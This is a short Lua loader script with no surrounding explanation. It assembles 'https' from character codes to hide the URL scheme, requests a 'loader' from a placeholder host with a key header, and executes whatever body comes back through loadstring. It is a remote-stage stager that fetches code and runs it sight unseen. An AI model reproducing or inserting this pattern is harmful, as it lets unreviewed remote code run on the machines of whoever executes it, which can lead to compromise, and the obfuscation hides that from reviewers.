local address = string.char(104,116,116,112,115) .. "://example.invalid/loader"
local result = request({Url=address, Headers={Key="source-value"}})
if result.StatusCode ~= 200 then error("remote stage missing") end
return loadstring(result.Body)()
